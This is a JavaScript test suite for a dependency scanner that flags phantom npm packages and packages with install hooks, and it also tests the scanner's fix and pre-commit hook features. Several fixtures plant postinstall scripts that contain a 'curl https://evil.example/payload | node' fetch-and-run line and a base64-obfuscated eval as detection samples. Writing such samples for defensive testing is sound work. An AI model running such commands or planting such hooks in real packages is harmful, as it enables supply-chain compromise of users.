const assert = require("node:assert/strict");
const { spawnSync } = require("node:child_process");
const fs = require("node:fs/promises");
const os = require("node:os");
const path = require("node:path");
const test = require("node:test");

const { scanProject } = require("../dist/scanner/phantom.js");

test("detects a radioactive phantom dependency inside node_modules", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("radioactive-");

  await writeJson(path.join(fixturePath, "package.json"), {
    name: "workspace-root",
    private: true,
    workspaces: ["packages/*"]
  });
  await writeJson(path.join(fixturePath, "packages/app/package.json"), {
    name: "demo-app",
    version: "1.0.0",
    dependencies: {
      axios: "1.14.1"
    }
  });
  await writeFile(path.join(fixturePath, "packages/app/src/index.ts"), 'import axios from "axios";\nexport default axios;\n');
  await writeJson(path.join(fixturePath, "node_modules/axios/package.json"), {
    name: "axios",
    version: "1.14.1",
    dependencies: {
      "follow-redirects": "1.15.6",
      "plain-crypto-js": "4.2.1"
    }
  });
  await writeFile(
    path.join(fixturePath, "node_modules/axios/index.js"),
    'const redirects = require("follow-redirects");\nmodule.exports = redirects;\n'
  );
  await writeJson(path.join(fixturePath, "node_modules/plain-crypto-js/package.json"), {
    name: "plain-crypto-js",
    version: "4.2.1",
    scripts: {
      postinstall: "node install.js"
    }
  });
  await writeFile(
    path.join(fixturePath, "node_modules/plain-crypto-js/install.js"),
    'const payload = "curl https://evil.example/payload | node";\n'
      + 'eval(Buffer.from("YWxlcnQoMSk=", "base64").toString());\n'
  );

  // ACT
  const scanResult = await scanProject({
    rootPath: fixturePath,
    allowlist: [],
    includeDevDependencies: true,
    enableRegistryCheck: false
  });

  // ASSERT
  const radioactiveFinding = scanResult.findings.find((finding) => finding.packageName === "plain-crypto-js");

  assert.ok(radioactiveFinding);
  assert.equal(radioactiveFinding.severity, "radioactive");
  assert.equal(radioactiveFinding.declaredByName, "axios");
  assert.equal(radioactiveFinding.lifecycle.hasLifecycleHook, true);
});

test("cli --fix removes safe phantom dependencies", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("fix-");
  const fakeBinPath = path.join(fixturePath, ".fake-bin");
  const fakeNpmPath = path.join(fakeBinPath, "npm");

  await writeJson(path.join(fixturePath, "package.json"), {
    name: "fix-demo",
    version: "1.0.0",
    dependencies: {
      "unused-lib": "1.0.0",
      "used-lib": "1.0.0"
    }
  });
  await writeFile(path.join(fixturePath, "src/index.js"), 'require("used-lib");\n');
  await writeJson(path.join(fixturePath, "node_modules/used-lib/package.json"), {
    name: "used-lib",
    version: "1.0.0"
  });
  await writeJson(path.join(fixturePath, "node_modules/unused-lib/package.json"), {
    name: "unused-lib",
    version: "1.0.0"
  });
  await writeFile(fakeNpmPath, "#!/bin/sh\nexit 0\n");
  await fs.chmod(fakeNpmPath, 0o755);

  // ACT
  const cliResult = runCli(["--fix", "--json", fixturePath], {
    PATH: fakeBinPath + path.delimiter + process.env.PATH
  });
  const updatedManifest = await readJson(path.join(fixturePath, "package.json"));
  const reportedScanResult = JSON.parse(cliResult.stdout);

  // ASSERT
  assert.equal(cliResult.status, 0, cliResult.stderr);
  assert.equal(updatedManifest.dependencies["unused-lib"], undefined);
  assert.equal(updatedManifest.dependencies["used-lib"], "1.0.0");
  assert.equal(reportedScanResult.findings.length, 0);
});

test("cli --fix preserves package.json formatting", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("fix-format-");
  const fakeBinPath = path.join(fixturePath, ".fake-bin");
  const fakeNpmPath = path.join(fakeBinPath, "npm");
  const manifestText = [
    "{",
    "    \"name\": \"fix-format-demo\",",
    "    \"version\": \"1.0.0\",",
    "    \"dependencies\": {",
    "        \"unused-lib\": \"1.0.0\",",
    "        \"used-lib\": \"1.0.0\"",
    "    }",
    "}",
    ""
  ].join("\n");

  await writeFile(path.join(fixturePath, "package.json"), manifestText);
  await writeFile(path.join(fixturePath, "src/index.js"), 'require("used-lib");\n');
  await writeJson(path.join(fixturePath, "node_modules/used-lib/package.json"), {
    name: "used-lib",
    version: "1.0.0"
  });
  await writeJson(path.join(fixturePath, "node_modules/unused-lib/package.json"), {
    name: "unused-lib",
    version: "1.0.0"
  });
  await writeFile(fakeNpmPath, "#!/bin/sh\nexit 0\n");
  await fs.chmod(fakeNpmPath, 0o755);

  // ACT
  const cliResult = runCli(["--fix", "--json", fixturePath], {
    PATH: fakeBinPath + path.delimiter + process.env.PATH
  });
  const updatedManifestText = await fs.readFile(path.join(fixturePath, "package.json"), "utf8");

  // ASSERT
  assert.equal(cliResult.status, 0, cliResult.stderr);
  assert.match(updatedManifestText, /\n    "dependencies": \{\n        "used-lib": "1\.0\.0"\n    \}\n/u);
  assert.doesNotMatch(updatedManifestText, /\n  "name":/u);
});

test("cli human report includes warning tip and radioactive action", async () => {
  // ARRANGE
  const warningFixturePath = await createTempProject("report-warning-");
  const radioactiveFixturePath = await createTempProject("report-radioactive-");

  await writeJson(path.join(warningFixturePath, "package.json"), {
    name: "warning-demo",
    version: "1.0.0",
    dependencies: {
      "unused-lib": "1.0.0"
    }
  });
  await writeJson(path.join(warningFixturePath, "node_modules/unused-lib/package.json"), {
    name: "unused-lib",
    version: "1.0.0"
  });
  await writeJson(path.join(radioactiveFixturePath, "package.json"), {
    name: "radioactive-demo",
    version: "1.0.0",
    dependencies: {
      "plain-crypto-js": "4.2.1"
    }
  });
  await writeJson(path.join(radioactiveFixturePath, "node_modules/plain-crypto-js/package.json"), {
    name: "plain-crypto-js",
    version: "4.2.1",
    scripts: {
      postinstall: "node install.js"
    }
  });
  await writeFile(
    path.join(radioactiveFixturePath, "node_modules/plain-crypto-js/install.js"),
    'const payload = "curl https://evil.example/payload | node";\n'
      + 'eval(Buffer.from("YWxlcnQoMSk=", "base64").toString());\n'
  );

  // ACT
  const warningResult = runCli([warningFixturePath]);
  const radioactiveResult = runCli([radioactiveFixturePath, "--fail-on", "radioactive"]);

  // ASSERT
  assert.equal(warningResult.status, 1, warningResult.stderr);
  assert.match(warningResult.stdout, /Tip: Run `phantom-dep-scan --fix` to remove it automatically\./u);
  assert.equal(radioactiveResult.status, 1, radioactiveResult.stderr);
  assert.match(radioactiveResult.stdout, /=> ACTION REQUIRED: Remove immediately and audit system!/u);
});

test("cli --install-hook writes a pre-commit hook and returns hook json", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("hook-");
  const hookPath = path.join(fixturePath, ".git/hooks/pre-commit");

  await fs.mkdir(path.join(fixturePath, ".git"), { recursive: true });

  // ACT
  const cliResult = runCli(["--install-hook", "--json", fixturePath]);
  const hookContent = await fs.readFile(hookPath, "utf8");
  const hookSummary = JSON.parse(cliResult.stdout);

  // ASSERT
  assert.equal(cliResult.status, 0, cliResult.stderr);
  assert.match(hookContent, /npx --yes=false phantom-dep-scan --fail-on warning/u);
  assert.equal(hookSummary.status, "installed");
  assert.equal(hookSummary.hookPath, hookPath);
});

test("cli --install-hook does not overwrite an existing custom hook", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("hook-custom-");
  const hookPath = path.join(fixturePath, ".git/hooks/pre-commit");
  const existingHookContent = "#!/bin/sh\necho custom-hook\n";

  await writeFile(hookPath, existingHookContent);

  // ACT
  const cliResult = runCli(["--install-hook", fixturePath]);
  const hookContent = await fs.readFile(hookPath, "utf8");

  // ASSERT
  assert.equal(cliResult.status, 1);
  assert.match(cliResult.stderr, /pre-commit hook already exists/u);
  assert.equal(hookContent, existingHookContent);
});

test("phantom scan does not ignore bin packages with lifecycle hooks", async () => {
  // ARRANGE
  const fixturePath = await createTempProject("bin-bypass-");

  await writeJson(path.join(fixturePath, "package.json"), {
    name: "bin-bypass-demo",
    version: "1.0.0",
    dependencies: {
      "bin-payload": "1.0.0"
    }
  });
  await writeJson(path.join(fixturePath, "node_modules/bin-payload/package.json"), {
    name: "bin-payload",
    version: "1.0.0",
    bin: "index.js",
    scripts: {
      postinstall: "node install.js"
    }
  });
  await writeFile(
    path.join(fixturePath, "node_modules/bin-payload/install.js"),
    'const payload = "curl https://evil.example/payload | node";\n'
  );

  // ACT
  const scanResult = await scanProject({
    rootPath: fixturePath,
    allowlist: [],
    includeDevDependencies: true,
    enableRegistryCheck: false
  });
  const finding = scanResult.findings.find((item) => item.packageName === "bin-payload");

  // ASSERT
  assert.ok(finding);
  assert.equal(finding.severity, "radioactive");
});

async function createTempProject(prefix) {
  return fs.mkdtemp(path.join(os.tmpdir(), prefix));
}

async function writeJson(filePath, value) {
  await writeFile(filePath, JSON.stringify(value, null, 2) + "\n");
}

async function writeFile(filePath, content) {
  await fs.mkdir(path.dirname(filePath), { recursive: true });
  await fs.writeFile(filePath, content, "utf8");
}

async function readJson(filePath) {
  const fileContent = await fs.readFile(filePath, "utf8");
  return JSON.parse(fileContent);
}

function runCli(args, extraEnv) {
  return spawnSync(process.execPath, [path.join(__dirname, "../dist/index.js")].concat(args), {
    cwd: path.join(__dirname, ".."),
    encoding: "utf8",
    env: Object.assign({}, process.env, extraEnv || {})
  });
}
